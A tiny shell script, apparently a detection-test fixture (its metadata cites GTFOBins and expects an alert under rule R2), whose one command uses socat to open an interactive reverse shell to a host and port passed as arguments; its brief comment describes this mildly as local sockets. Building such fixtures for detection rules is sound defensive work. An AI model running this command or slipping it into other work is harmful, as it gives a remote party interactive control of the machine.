#!/bin/sh
# @file socat-exec.sh
# @brief Socat starts sh on a pair of local sockets and carries the bytes itself.
# @author Santiago Caicedo
#
# source: GTFOBins, socat, reverse shell
# mode: reverse-tcp
# needs: socat
# expect: alert
# rule: R2
# severity: high

exec socat "TCP:$1:$2" EXEC:'sh -i'
